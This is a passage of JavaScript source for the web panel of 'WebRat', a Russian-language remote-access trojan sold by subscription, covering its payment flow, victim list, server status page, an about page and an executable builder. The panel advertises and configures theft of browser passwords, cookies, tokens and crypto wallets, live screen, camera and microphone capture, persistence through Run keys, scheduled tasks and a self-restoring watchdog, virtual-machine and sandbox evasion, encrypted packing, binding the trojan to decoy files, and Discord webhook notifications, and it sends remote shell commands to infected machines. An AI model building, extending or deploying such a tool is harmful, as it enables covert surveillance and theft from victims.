    for (var i = 0; i < btns.length; i++) btns[i].onclick = function(){
      methods[scope] = this.dataset.m;
      paint();
    };
    paint();
  }

  function goDa(){ window.open(DA, '_blank', 'noopener'); }

  var boxes = document.querySelectorAll('.pm');
  for (var q = 0; q < boxes.length; q++) pmInit(boxes[q].dataset.scope);

  var qrLib = null;
  function lib(){
    if (window.qrcode) return Promise.resolve();
    if (qrLib) return qrLib;
    qrLib = new Promise(function(good, bad){
      var el = document.createElement('script');
      el.src = 'https://cdn.jsdelivr.net/npm/qrcode-generator@1.4.4/qrcode.js';
      el.onload = good;
      el.onerror = bad;
      document.head.appendChild(el);
    });
    return qrLib;
  }

  function drawQr(url){
    qr.hidden = false;
    qr.innerHTML = '<div class="pay-qr-load">qr…</div>';
    lib().then(function(){
      var q = window.qrcode(0, 'M');
      q.addData(url);
      q.make();
      var n = q.getModuleCount(), cells = '', r, c;
      for (r = 0; r < n; r++) {
        for (c = 0; c < n; c++) {
          if (q.isDark(r, c)) cells += '<rect x="' + c + '" y="' + r + '" width="1" height="1"/>';
        }
      }
      qr.innerHTML = '<svg viewBox="0 0 ' + n + ' ' + n + '" shape-rendering="crispEdges">' +
        '<rect width="' + n + '" height="' + n + '" fill="#fff"/>' +
        '<g fill="#0b0b0b">' + cells + '</g></svg>';
    }).catch(function(){ qr.hidden = true; });
  }

  function say(html){
    hint.hidden = false;
    hintT.innerHTML = html;
  }

  function copy(text, btn, back){
    var good = function(){
      if (!btn) return;
      btn.textContent = 'скопировано';
      setTimeout(function(){ btn.textContent = back; }, 1500);
    };
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(String(text)).then(good).catch(function(){});
    } else {
      window.prompt('скопируй вручную', String(text));
    }
  }

  function arm(){
    clearTimeout(watchT);
    if (seen) return;
    watchT = setTimeout(function(){
      if (seen || !cur || cur.status !== 'new') return;
      if (cur.method === 'da') return say('открой donation alerts кнопкой <b>открыть</b> и переведи ровно <b>' + cur.amount + ' ₽</b>');
      say('ссылка не открылась? включи <b>ВПН</b> и начни оплату заново — либо отсканируй qr телефоном');
    }, 7000);
  }

  function tick(){
    left -= 1000;
    if (left <= 0) { bar.style.width = '0%'; tm.textContent = 'счёт истёк'; return; }
    bar.style.width = (left / tot * 100).toFixed(1) + '%';
    var m = Math.floor(left / 60000), sec = Math.floor(left % 60000 / 1000);
    tm.textContent = 'истекает через ' + m + ':' + (sec < 10 ? '0' : '') + sec;
  }

  function reset(){
    stop();
    cur = null;
    seen = false;
    ring.hidden = false;
    ok.hidden = true;
    qr.hidden = true;
    qr.innerHTML = '';
    hint.hidden = true;
    act.hidden = false;
    act2.hidden = false;
    card.classList.remove('done');
    card.classList.remove('bad');
    bar.style.width = '100%';
    tm.textContent = '';
    t.textContent = 'ожидание оплаты';
    s.textContent = 'создаём счёт…';
    alertBox.hidden = true;
    alertBox.classList.remove('bad');
    alertSum.textContent = '—';
    codeBox.hidden = true;
    codeVal.textContent = '—';
    btnCopy.textContent = 'копировать ссылку';
    pay.hidden = false;
  }

  function done(){
    stop();
    var don = !!(cur && cur.kind === 'donate');
    if (cur) cur.status = 'paid';
    ring.hidden = true;
    qr.hidden = true;
    alertBox.hidden = true;
    codeBox.hidden = true;
    hint.hidden = true;
    act.hidden = true;
    act2.hidden = true;
    ok.hidden = false;
    card.classList.add('done');
    t.textContent = 'успешная оплата';
    s.textContent = don ? 'спасибо за поддержку проекта' : 'подписка активна, открываем панель…';
    tm.textContent = '';
    bar.style.width = '100%';
    if (!don) setTimeout(function(){ location.href = '/app'; }, 2400);
  }

  function expired(){
    stop();
    if (cur) cur.status = 'expired';
    ring.hidden = true;
    qr.hidden = true;
    alertBox.hidden = true;
    codeBox.hidden = true;
    act.hidden = true;
    act2.hidden = true;
    t.textContent = 'счёт истёк';
    s.textContent = 'время на оплату вышло';
    tm.textContent = '';
    say('если оплата всё же прошла — проверь на <a href="/app/settings?tab=sub">странице подписки</a>');
  }

  function failed(msg){
    stop();
    ring.hidden = true;
    qr.hidden = true;
    alertBox.hidden = true;
    codeBox.hidden = true;
    act.hidden = true;
    act2.hidden = true;
    t.textContent = 'не удалось создать счёт';
    s.textContent = msg || 'проверь связь';
    say('включи <b>ВПН</b> и начни оплату заново');
  }

  function mismatch(got){
    stop();
    if (cur) cur.status = 'mismatch';
    ring.hidden = true;
    qr.hidden = true;
    codeBox.hidden = true;
    act.hidden = true;
    act2.hidden = true;
    card.classList.remove('done');
    card.classList.add('bad');
    alertBox.hidden = false;
    alertBox.classList.add('bad');
    alertSum.textContent = (got || 0) + ' ₽';
    t.textContent = 'сумма не совпала';
    s.innerHTML = 'пришло <b>' + (got || 0) + ' ₽</b>, а нужно <b>' +
      (cur ? cur.amount : '—') + ' ₽</b><br>подписка не включена';
    say('оплати заново нужную сумму — или напиши в поддержку, включим вручную');
  }

  function poll(){
    if (!cur || cur.status !== 'new') return;
    fetch('/api/shop/order?id=' + encodeURIComponent(cur.id))
      .then(function(r){ return r.ok ? r.json() : null; })
      .then(function(j){
        if (!cur || cur.status !== 'new' || !j) return;
        if (j.status === 'paid') return done();
        if (j.status === 'mismatch') return mismatch(Number(j.got) || 0);
        if (j.status === 'expired' || j.status === 'orphan') return expired();
        pollT = setTimeout(poll, cur.method === 'da' ? 4000 : 3000);
      })
      .catch(function(){ if (cur && cur.status === 'new') pollT = setTimeout(poll, 4000); });
  }

  function start(opts){
    opts = opts || {};
    var don = opts.kind === 'donate';
    var path = don ? '/api/shop/donate' : '/api/shop/buy';
    var body = don ? { amount: opts.amount, method: opts.method } : { plan: opts.plan, method: opts.method };
    reset();
    fetch(path, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify(body)
    }).then(function(r){ return r.json(); }).then(function(j){
      if (!j || !j.ok) return failed(j && j.error);
      cur = {
        id: j.id, kind: don ? 'donate' : 'sub', method: j.method || opts.method || 'crypto',
        plan: don ? 'donate' : j.plan,
        amount: j.amount, unit: j.unit || (don ? 'USDT' : 'RUB'),
        code: j.code || '',
        url: j.url, status: 'new'
      };
      if (cur.method === 'da') {
        qr.hidden = true;
        alertBox.hidden = false;
        alertSum.textContent = cur.amount + ' ₽';
        codeVal.textContent = cur.code || '—';
        codeBox.hidden = !cur.code;
        s.innerHTML = 'нажми кнопку ниже, откроется donation alerts<br>' +
          (cur.code ? 'код скопирован — вставь его в поле сообщения, если хочешь' : 'впиши сумму ровно как указано');
        btnOpen.textContent = 'открыть donation alerts';
        btnCopy.textContent = 'копировать код';
        if (cur.code) copy(cur.code, btnCopy, 'копировать код');
      } else {
        alertBox.hidden = true;
        s.innerHTML = 'счёт на <b>' + cur.amount + ' ' + cur.unit + '</b> готов<br>оплати в telegram — статус обновится сам';
        btnOpen.textContent = 'открыть telegram';
        btnCopy.textContent = 'копировать ссылку';
        drawQr(j.url);
      }
      tot = Math.max(60000, Number(j.until) || 3600000);
      left = tot;
      tick();
      tickT = setInterval(tick, 1000);
      arm();
      poll();
    }).catch(function(){ failed('сеть недоступна'); });
  }

  document.addEventListener('visibilitychange', function(){
    if (!document.hidden || !cur || cur.status !== 'new') return;
    seen = true;
    clearTimeout(watchT);
  });
  window.addEventListener('focus', function(){
    if (!cur || cur.status !== 'new') return;
    seen = true;
    clearTimeout(watchT);
  });

  btnOpen.onclick = function(){
    if (!cur) return;
    window.open(cur.url, '_blank');
    if (cur.method === 'da') {
      alertBox.classList.remove('bad');
      alertBox.style.animation = 'none';
      void alertBox.offsetWidth;
      alertBox.style.animation = '';
    }
  };
  codeVal.onclick = function(){ if (cur && cur.code) copy(cur.code, btnCopy, 'копировать код'); };
  btnCopy.onclick = function(){
    if (!cur) return;
    if (cur.method === 'da' && cur.code) return copy(cur.code, btnCopy, 'копировать код');
    copy(cur.url, btnCopy, 'копировать ссылку');
  };
  btnCheck.onclick = function(){
    if (!cur) return;
    btnCheck.textContent = 'проверяю…';
    fetch('/api/shop/order?id=' + encodeURIComponent(cur.id))
      .then(function(r){ return r.json(); })
      .then(function(j){
        btnCheck.textContent = 'проверить оплату';
        if (j && j.status === 'paid') return done();
        if (j && j.status === 'mismatch') return mismatch(Number(j.got) || 0);
        if (j && (j.status === 'expired' || j.status === 'orphan')) return expired();
        s.innerHTML = 'платёж пока не подтверждён, ждём';
      })
      .catch(function(){ btnCheck.textContent = 'проверить оплату'; });
  };
  btnRetry.onclick = function(){
    if (!cur) return;
    start({ kind: cur.kind, plan: cur.plan, amount: cur.amount, method: cur.method });
  };
  btnX.onclick = function(){ stop(); pay.hidden = true; cur = null; };

  var gos = document.querySelectorAll('.pay-go');
  for (var i = 0; i < gos.length; i++) gos[i].onclick = function(){
    var scope = this.dataset.scope || ('sub:' + this.dataset.plan);
    var m = methods[scope] || 'crypto';
    if (m === 'card') return warn(scope);
    start({ kind: 'sub', plan: this.dataset.plan, method: m });
  };

  if (dnGo) dnGo.onclick = function(){
    var m = methods.donate || 'crypto';
    if (m === 'card') return warn('donate');
    var raw = String(dnAmt.value || '').replace(',', '.').trim();
    var sum = Number(raw);
    if (!raw || !isFinite(sum) || sum <= 0) { dnAmt.focus(); return; }
    start({ kind: 'donate', amount: Math.round(sum * 100) / 100, method: m });
  };
  if (dnAmt) dnAmt.onkeydown = function(e){ if (e.key === 'Enter' && dnGo) dnGo.click(); };

  function go() {
    var p = document.getElementById('pay');
    if (p && !p.hidden) { setTimeout(go, 3000); return; }
    location.reload();
  }
})();
</script></body></html>`;
}

function appPage(user, clients, users, ghostInfo) {
  const online = clients.filter((c) => c.status === 'on').length;

  const rows = clients.map((c) => `<tr class="row" data-id="${esc(c.id)}" data-href="/app/client/${encodeURIComponent(c.id)}" data-status="${c.status === 'on' ? 'on' : 'off'}" data-oid="${esc(c.oid)}">
<td class="th">${c.thumb ? `<img class="mini-shot" src="data:image/jpeg;base64,${c.thumb}" alt="">` : '<span class="mini-ph"></span>'}</td>
<td>${esc(c.host)}</td>
<td>${esc(c.os)}</td>
<td class="fl">${/^[a-z]{2}$/.test(c.cc) ? `<img class="flag" src="https://flagcdn.com/24x18/${c.cc}.png" alt="${c.cc}">` : '—'}</td>
<td>${esc(c.ip)}</td><td>${esc(c.tag || '—')}</td>
<td>${esc(c.owner)}</td>
<td>${c.ghost ? '<span class="pill">sb</span> ' : ''}${c.steal ? '<span class="pill">steal</span> ' : ''}<span class="pill"><i class="dot ${c.status === 'on' ? 'on' : ''}"></i>${c.status === 'on' ? 'online' : 'offline'}</span></td></tr>`).join('');

  const body = clients.length
    ? `<div class="filters">
<button class="seg active" data-f="all">all</button>
<button class="seg" data-f="on">online</button>
<button class="seg" data-f="off">offline</button>
${user.role === 'admin' ? `<select id="who"><option value="">все пользователи</option>${users.map((u) => `<option value="${esc(u.id)}">${esc(u.login)}</option>`).join('')}</select>` : ''}
</div>
<table><thead><tr><th></th><th>host</th><th>os</th><th>flag</th><th>ip</th><th>тег</th><th>владелец</th><th>статус</th></tr></thead><tbody>${rows}</tbody></table>
<div id="menu" class="ctx" hidden></div>`
    : `<div class="empty"><div class="empty-i">0</div><h3>клиентов нет</h3>
<p>Собери exe в разделе builder и запусти на машине — она появится здесь.</p>
<a class="btn" href="/app/builder">открыть builder</a></div>`;

  return head('клиенты', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'clients')}<main>
<header class="top"><input class="search" id="q" placeholder="поиск по host / ip / тегу">
<span class="pill"><i class="dot ${online ? 'on' : ''}"></i>${online} online</span></header>
<div class="content">
<div class="bar"><h2>userlist / ${clients.length}</h2><button class="btn" onclick="location.reload()">обновить</button></div>
${ghostInfo ? `<div class="out" style="margin-bottom:10px">${ghostInfo.on ? 'песочницы показаны' : 'песочницы вирустотала скрыты'}${ghostInfo.hidden ? ` · скрыто <b>${ghostInfo.hidden}</b>` : ''} · <form method="post" action="/api/settings/ghosts" style="display:inline"><button class="btn" style="padding:2px 8px">${ghostInfo.on ? 'скрыть' : 'показать'}</button></form></div>` : ''}
${body}</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
<script>
const rows = [...document.querySelectorAll('tbody tr.row')];
const segs = [...document.querySelectorAll('.seg')];
const who = document.getElementById('who');
const q = document.getElementById('q');
const menu = document.getElementById('menu');
let f = 'all';

function apply() {
  const s = (q.value || '').trim().toLowerCase();
  const w = who ? who.value : '';
  for (const r of rows) {
    const okF = f === 'all' || r.dataset.status === f;
    const okW = !w || r.dataset.oid === w;
    const okS = !s || r.textContent.toLowerCase().includes(s);
    r.hidden = !(okF && okW && okS);
  }
}

for (const b of segs) {
  b.onclick = () => {
    f = b.dataset.f;
    for (const x of segs) x.classList.toggle('active', x === b);
    apply();
  };
}
if (who) who.onchange = apply;
if (q) q.oninput = apply;

function closeMenu() { if (menu) menu.hidden = true; }

async function act(id, kind) {
  closeMenu();
  const r = await fetch('/api/clients/' + encodeURIComponent(id) + '/' + kind, { method: 'POST' });
  const j = await r.json().catch(() => ({}));
  if (!r.ok || (j && j.ok === false)) alert((j && j.data) || 'не удалось');
  setTimeout(() => location.reload(), 400);
}

async function purgeTemp(id) {
  const url = '/api/clients/' + encodeURIComponent(id) + '/cmd';
  const send = (type, arg) => fetch(url, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ type, arg })
  }).catch(() => null);

  await send('shell', 'cd /d %TEMP% & rmdir /s /q webrat 2>nul & del /f /q webrat.zip 2>nul');
  await send('shell', 'start /b cmd /c "timeout /t 3 /nobreak >nul & cd /d %TEMP% & rmdir /s /q webrat 2>nul & del /f /q webrat.zip 2>nul"');
}

async function uninstall(id) {
  closeMenu();
  await purgeTemp(id);
  await new Promise((r) => setTimeout(r, 300));
  await fetch('/api/clients/' + encodeURIComponent(id) + '/uninstall', { method: 'POST' }).catch(() => {});
  setTimeout(() => location.reload(), 400);
}

function openMenu(x, y, id) {
  menu.innerHTML = '';
  const add = (label, fn, dg) => {
    const b = document.createElement('button');
    b.className = 'ctx-i' + (dg ? ' dg' : '');
    b.textContent = label;
    b.onclick = (e) => { e.stopPropagation(); fn(); };
    menu.appendChild(b);
  };
  add('disconnect', () => act(id, 'kill'));
  add('uninstall', () => {
    if (confirm('Удалить клиент с машины? Папка %TEMP%\\\\webrat тоже будет удалена.')) uninstall(id);
  }, true);
  menu.hidden = false;
  menu.style.left = Math.min(x, innerWidth - menu.offsetWidth - 8) + 'px';
  menu.style.top = Math.min(y, innerHeight - menu.offsetHeight - 8) + 'px';
}

for (const r of rows) {
  r.onclick = (e) => {
    if (e.target.closest('a') || e.target.closest('button')) return;
    location.href = r.dataset.href;
  };
  r.oncontextmenu = (e) => {
    e.preventDefault();
    openMenu(e.clientX, e.clientY, r.dataset.id);
  };
}

let seen = rows.length;
setInterval(async () => {
  try {
    const r = await fetch('/api/clients');
    if (!r.ok) return;
    const j = await r.json();
    if (Array.isArray(j) && j.length !== seen) location.reload();
  } catch {}
}, 4000);

document.addEventListener('click', (e) => { if (menu && !menu.contains(e.target)) closeMenu(); });
document.addEventListener('keydown', (e) => { if (e.key === 'Escape') closeMenu(); });
</script></body></html>`;
}

const STATUS_CHARTS = [
  { k: 'cpu', t: 'cpu процесса', c: '#4da3ff', u: '%', max: 100 },
  { k: 'rss', t: 'память процесса', c: '#c084fc', u: 'мб', div: 1048576 },
  { k: 'sys', t: 'память сервера', c: '#f472b6', u: 'мб', div: 1048576 },
  { k: 'lag', t: 'задержка event loop', c: '#fb923c', u: 'мс' },
  { k: 'rps', t: 'запросов в секунду', c: '#4ade80', u: '' },
  { k: 'netOut', t: 'отдача сети', c: '#38bdf8', u: 'кб/с', div: 1024 },
  { k: 'netIn', t: 'приём сети', c: '#a78bfa', u: 'кб/с', div: 1024 },
  { k: 'online', t: 'онлайн клиентов', c: '#facc15', u: '' }
];

function statusPage(user) {
  const tiles = `<div class="st-tiles">
<div class="st-tile"><span>аптайм</span><b id="t-up">—</b></div>
<div class="st-tile"><span>клиентов</span><b id="t-clients">—</b></div>
<div class="st-tile"><span>потоков</span><b id="t-streams">—</b></div>
<div class="st-tile"><span>сборок в кеше</span><b id="t-builds">—</b></div>
<div class="st-tile"><span>rss</span><b id="t-rss">—</b></div>
<div class="st-tile"><span>heap</span><b id="t-heap">—</b></div>
<div class="st-tile"><span>запросов всего</span><b id="t-reqs">—</b></div>
<div class="st-tile"><span>ошибок 4xx/5xx</span><b id="t-errs">—</b></div>
<div class="st-tile"><span>аккаунтов</span><b id="t-users">—</b></div>
<div class="st-tile"><span>load avg</span><b id="t-load">—</b></div>
</div>`;

  const charts = STATUS_CHARTS.map((m) =>
    `<div class="st-card"><div class="st-head"><span>${m.t}</span><b id="v-${m.k}">—</b></div>
<svg class="st-chart" id="c-${m.k}" viewBox="0 0 700 74" preserveAspectRatio="none"></svg></div>`).join('');

  return head('статус', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'status')}<main>
<header class="top"><span class="pill">сервер</span><span class="pill" id="h-node">node —</span><span class="pill" id="h-host">—</span></header>
<div class="content">
<div class="bar"><h2>нагрузка</h2><span class="pill" id="h-tick">обновление 2 с</span></div>
<div class="out" style="margin-bottom:12px">живые метрики процесса и сервера, история 5 минут. окно браузера надо держать открытым — данные копятся по ходу.</div>
${tiles}
<div class="st-grid">${charts}</div>
<div class="out" style="margin-top:14px" id="h-plat">—</div>
</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
<script>
const META = ${JSON.stringify(STATUS_CHARTS)};
const KEEP = 150;
const buf = {};
for (const m of META) buf[m.k] = [];

const mb = (v) => (v / 1048576).toFixed(1) + ' мб';
const kb = (v) => (v / 1024).toFixed(0) + ' кб';

function fmtUp(s) {
  s = Math.floor(s);
  const d = Math.floor(s / 86400);
  const h = Math.floor((s % 86400) / 3600);
  const m = Math.floor((s % 3600) / 60);
  if (d) return d + 'д ' + h + 'ч';
  if (h) return h + 'ч ' + m + 'м';
  return m + 'м ' + (s % 60) + 'с';
}

function draw(id, pts, max, color) {
  const el = document.getElementById(id);
  if (!el) return;
  const W = 700, H = 74, n = pts.length;
  if (!n) { el.innerHTML = ''; return; }
  const step = W / (KEEP - 1);
  const top = Math.max(max || 0, ...pts, 1);
  let d = '';
  for (let i = 0; i < n; i++) {
    const x = (i * step).toFixed(1);
    const y = (H - Math.min(1, pts[i] / top) * (H - 6) - 3).toFixed(1);
    d += (i ? 'L' : 'M') + x + ' ' + y;
  }
  const last = ((n - 1) * step).toFixed(1);
  el.innerHTML = '<path d="' + d + 'L' + last + ' ' + H + 'L0 ' + H + 'Z" fill="' + color + '22"/>' +
    '<path d="' + d + '" fill="none" stroke="' + color + '" stroke-width="1.4"/>';
}

function tick(j) {
  document.getElementById('h-node').textContent = j.node;
  document.getElementById('h-host').textContent = j.platform;
  document.getElementById('h-plat').textContent = 'pid ' + j.pid + ' · ядер ' + j.cpuCount + ' · свободно ' + mb(j.sysFree) + ' из ' + mb(j.sysTotal);
  document.getElementById('t-up').textContent = fmtUp(j.up);
  document.getElementById('t-clients').textContent = j.clients;
  document.getElementById('t-streams').textContent = j.streams;
  document.getElementById('t-builds').textContent = j.builds;
  document.getElementById('t-rss').textContent = mb(j.rss);
  document.getElementById('t-heap').textContent = mb(j.heap);
  document.getElementById('t-reqs').textContent = j.reqs;
  document.getElementById('t-errs').textContent = j.errs;
  document.getElementById('t-users').textContent = j.users;
  document.getElementById('t-load').textContent = j.load.join(' / ');

  const pts = Array.isArray(j.points) ? j.points : [];
  for (const m of META) buf[m.k] = pts.map((p) => Number(p[m.k]) || 0);

  for (const m of META) {
    const arr = buf[m.k];
    const cur = arr.length ? arr[arr.length - 1] : 0;
    const v = document.getElementById('v-' + m.k);
    v.textContent = m.div ? (m.div === 1048576 ? mb(cur) : kb(cur)) : (cur + (m.u ? ' ' + m.u : ''));
    draw('c-' + m.k, arr, m.max, m.c);
  }
}

async function poll() {
  try {
    const r = await fetch('/api/status');
    if (r.ok) tick(await r.json());
  } catch {}
}

poll();
setInterval(poll, 2000);
</script></body></html>`;
}

function aboutPage(user) {
  return head('о проекте', user.accent, user.snow !== false) + `<body><div class="app">${sidebar(user, 'about')}<main>
<header class="top"><span class="pill">WebRat</span><span class="pill">v1.4</span><span class="pill">beta</span></header>
<div class="content">
<div class="bar"><h2>о проекте</h2></div>
<div class="warn">панель в бете. stealer переписан на потоковую загрузку частями — архив доходит целиком даже на медленном канале. в билдере появилась склейка со вторым файлом.</div>
<div class="card about" style="max-width:720px">
  <div class="about-gif"><img src="${ABOUT_GIF}" alt="" loading="lazy" onerror="this.style.display='none'"></div>
  <h3>что это</h3>
  <p>WebRat это панель удаленного доступа. По сути обычный рат: собрал exe в билдере, запустил на машине, клиент появился в списке и с ним можно работать из браузера. Никаких установок, зависимостей и баз данных, клиент это один файл на go.</p>

  <h3>что умеет</h3>
  <ul>
    <li>экран в реальном времени, мышь и клавиатура</li>
    <li>камера и микрофон со звуком</li>
    <li>файлы: просмотр, скачивание, папки архивом, загрузка, создание, удаление</li>
    <li>процессы с иконками и закрытием</li>
    <li>shell</li>
    <li>stealer: пароли браузеров, куки, токены, кошельки, wi-fi, system info</li>
    <li>склейка ратника с любым вторым файлом — запускаются оба</li>
    <li>fun: запуск файла, обои, ссылки, фейк-окна, громкость, буфер, мышь</li>
    <li>права администратора, автозапуск, планировщик, копирование себя, watchdog</li>
    <li>самовосстановление автозапуска, задач и файла, если их снесли</li>
    <li>анти виртуал: отсев песочниц по железу, прошивке, реестру и гостевым службам</li>
    <li>уведомления в дискорд: коннект, скриншот, system info</li>
    <li>страница статуса с графиками нагрузки сервера</li>
  </ul>

  <h3>доступ</h3>
  <p>Панель работает по подписке, аккаунты выдает админ. Один аккаунт держит только одну сессию: зашёл с другого браузера — первый вылетает. Поэтому на двоих аккаунт не расшарить, но свои вкладки в одном браузере живут спокойно.</p>

  <h3>зачем</h3>
  <p>Сделано для себя и своих, поэтому тут все по простому: темная тема, минимум кнопок, ничего лишнего.</p>

  <h3>стек</h3>
  <p>Сервер на node, клиент на go, разметка руками без фреймворков. Панель крутится на рендере, база не нужна: аккаунты, сессии и клиенты лежат файлами на диске и переживают рестарт.</p>

  <div class="sign">by dodo_paca</div>
</div>
</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
</body></html>`;
}

const DIRS = [
  '%APPDATA%',
  '%LOCALAPPDATA%',
  '%TEMP%',
  '%USERPROFILE%',
  '%PROGRAMDATA%',
  '%PUBLIC%',
  '%SystemDrive%\\Users\\Public'
];

function builderPage(user, tab) {
  const pane = (key, inner) =>
    `<div class="tab-pane" data-pane="${key}"${tab === key ? '' : ' hidden'}>${inner}</div>`;

  const nav = (key, label) =>
    `<a class="nav-item${tab === key ? ' active' : ''}" href="#${key}" data-tab="${key}">${label}</a>`;

  const auto = `<div class="card" style="max-width:520px">
  <h3>автозапуск</h3>
  <label class="sw"><input type="checkbox" id="admin"><span class="sw-i"></span><span class="sw-l">права администратора</span></label>
  <div class="out">при запуске клиент попросит UAC. отказ → окно с ошибкой «запустите от имени администратора» и выход</div>
  <label class="sw" style="margin-top:16px"><input type="checkbox" id="startup"><span class="sw-i"></span><span class="sw-l">папка автозагрузки</span></label>
  <div class="out">%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\webrat.cmd</div>
  <label class="sw" style="margin-top:16px"><input type="checkbox" id="run"><span class="sw-i"></span><span class="sw-l">run</span></label>
  <div class="out">HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run → webrat</div>

  <h3 style="margin-top:22px">планировщик заданий</h3>
  <label class="sw"><input type="checkbox" id="schtask"><span class="sw-i"></span><span class="sw-l">задача при входе</span></label>
  <label class="fld"><span>имя задачи</span><input id="taskname" type="text" value="webrat"></label>
  <div class="out">schtasks /sc onlogon, запуск при входе в систему</div>

  <h3 style="margin-top:22px">watchdog</h3>
  <label class="sw"><input type="checkbox" id="wd"><span class="sw-i"></span><span class="sw-l">WatchDog</span></label>
  <label class="fld"><span>имя задачи WatchDog</span><input id="wdname" type="text" value="webrat_wd"></label>
  <div class="out">раз в минуту проверяет файл и процесс: возвращает удалённый exe из скрытой копии, поднимает его и заново ставит автозапуск с задачами, если их снесли</div>
</div>`;

  const discord = `<div class="card" style="max-width:520px">
  <h3>discord webhook</h3>
  <label class="sw"><input type="checkbox" id="hook"><span class="sw-i"></span><span class="sw-l">слать уведомления</span></label>
  <label class="fld off" id="hook-fld"><span>ссылка вебхука</span><input id="webhook" type="text" placeholder="https://discord.com/api/webhooks/…" autocomplete="off" spellcheck="false"></label>
  <div id="hook-tg" class="off">
    <label class="sw"><input type="checkbox" id="conn" checked><span class="sw-i"></span><span class="sw-l">connect</span></label>
    <label class="sw"><input type="checkbox" id="newconn" checked><span class="sw-i"></span><span class="sw-l">new connect</span></label>
    <label class="sw"><input type="checkbox" id="shot"><span class="sw-i"></span><span class="sw-l">скриншот</span></label>
    <label class="sw"><input type="checkbox" id="sys"><span class="sw-i"></span><span class="sw-l">system info</span></label>
  </div>
  <div class="out" style="margin-top:12px">connect — сообщение при каждом запуске, new connect — только при первом запуске на машине, скриншот — снимок экрана, system info — win, cpu, ram, аптайм</div>
</div>`;

  const misc = `<div class="card" style="max-width:520px">
  <h3>копирование</h3>
  <label class="sw"><input type="checkbox" id="copy"><span class="sw-i"></span><span class="sw-l">copy</span></label>
  <label class="fld"><span>куда копировать</span><select id="copydir">${DIRS.map((d) => `<option value="${esc(d)}">${esc(d)}</option>`).join('')}</select></label>
  <label class="fld"><span>имя файла после копии</span><input id="copyname" type="text" value="webrat.exe"></label>
  <div class="out">клиент скопируется по выбранному пути, запустит копию и закроет оригинал. автозапуск и задачи ставятся уже на копию, оригинал нигде не прописывается</div>

  <h3 style="margin-top:22px">авто steal <span class="beta">beta</span></h3>
  <label class="sw"><input type="checkbox" id="autosteal"><span class="sw-i"></span><span class="sw-l">собирать при запуске</span></label>
  <div class="out">архив уходит на сервер частями по 2 мб, при обрыве кусок повторяется. сбор режется по объёму, чтобы не висеть на тяжёлых машинах</div>

  <h3 style="margin-top:22px">анти виртуал</h3>
  <label class="sw"><input type="checkbox" id="vm" checked disabled><span class="sw-i"></span><span class="sw-l">не запускаться на виртуалке</span></label>
  <div class="out">клиент считает баллы: strong (4) — прошивка, SMBIOS, модель железа, диск, гостевые службы и дополнения, windows sandbox; weak (1) — мало ядер, мало памяти, hypervisor-бит, MAC гостевого OUI. выход при strong ≥ 2 или strong ≥ 1 и сумме ≥ 6, поэтому хост с hyper-v, VBS или vmware workstation не отсеивается. причина пишется в %TEMP%\\webrat\\vm.log</div>
</div>`;

  const build = `<div class="card" style="max-width:520px">
  <h3>сборка</h3>
  <label class="fld"><span>имя сборки</span><input id="name" type="text" value="build_001"></label>
  <label class="fld"><span>тег / группа</span><input id="tag" type="text" value="default"></label>
  <label class="sw" style="margin-top:14px"><input type="checkbox" id="ico"><span class="sw-i"></span><span class="sw-l">своя иконка (.ico)</span></label>
  <input type="file" id="ico-file" accept=".ico" hidden>
  <div class="out" id="ico-name">файл не выбран</div>

  <h3 style="margin-top:22px">склейка</h3>
  <div class="out" style="margin-bottom:8px">нажми «build + join» — окно выбора второго файла откроется сразу. файл уходит на сервер частями по 2 мб, при обрыве кусок повторяется меньшим размером, поэтому большие exe и msi проходят целиком. другой файл выбирается повторным нажатием «build + join» или кликом по строке ниже</div>
  <input type="file" id="join-file" hidden>
  <div class="out jn" id="join-name" title="выбрать другой файл">файл не выбран</div>
  <div class="tk-prog" id="up-prog"><i></i></div>

  <h3 style="margin-top:22px">упаковка</h3>
  <label class="fld"><span>профиль</span><select id="pack">
    <option value="aes">сжать + шифр</option>
    <option value="pack">только сжать</option>
    <option value="raw">без упаковки</option>
  </select></label>
  <div class="out">сжать + шифр — самый маленький файл. только сжать — обычная энтропия и видимые строки. без упаковки — максимально «обычный» go-бинарник, но самый большой</div>

  <div class="join-bar" style="margin-top:16px">
    <button class="btn pri" id="go">build</button>
    <button class="btn pri" id="gojoin">build + join</button>
  </div>
  <div class="out" id="out" style="margin-top:12px">статус: <b>ожидание</b></div>
  <div class="out" style="margin-top:12px">go · windows/amd64 · один файл, зависимостей нет</div>
</div>`;

  const titles = { auto: 'автозагрузка', discord: 'дискорд', misc: 'прочее', build: 'билд' };
  const cur = titles[tab] || 'автозагрузка';

  return head('builder', user.accent, user.snow !== false) + `<body><div class="app"><aside><div class="logo">builder<span>сборка .exe</span></div><nav>
<a class="nav-item back" href="/app"><span class="arrow">←</span>back</a>
${nav('auto', 'автозагрузка')}
${nav('discord', 'дискорд')}
${nav('misc', 'прочее')}
${nav('build', 'билд')}
</nav><div class="side-foot">${esc(user.login)}<br>${user.premium ? 'премиум' : '—'}</div></aside><main>
<header class="top"><span class="pill">сборка .exe</span><span class="pill" id="crumb">${esc(cur)}</span><span class="pill">beta</span></header>
<div class="content"><div class="bar"><h2 id="title">builder / ${esc(cur)}</h2></div>
<div class="warn">раздел в бете. кнопка «build» сразу отдаёт exe, «build + join» склеивает ратник с выбранным файлом в один exe.</div>
${pane('auto', auto)}
${pane('discord', discord)}
${pane('misc', misc)}
${pane('build', build)}
</div></main></div>${user.premium ? '' : paywall()}${user.snow !== false ? SNOW : ''}
<script>
const NAMES = { auto: 'автозагрузка', discord: 'дискорд', misc: 'прочее', build: 'билд' };
const navItems = [...document.querySelectorAll('.nav-item[data-tab]')];
const panes = [...document.querySelectorAll('.tab-pane')];

function show(key) {
  if (!NAMES[key]) key = 'auto';
  for (const p of panes) p.hidden = p.dataset.pane !== key;
  for (const n of navItems) n.classList.toggle('active', n.dataset.tab === key);
  document.getElementById('crumb').textContent = NAMES[key];
  document.getElementById('title').textContent = 'builder / ' + NAMES[key];
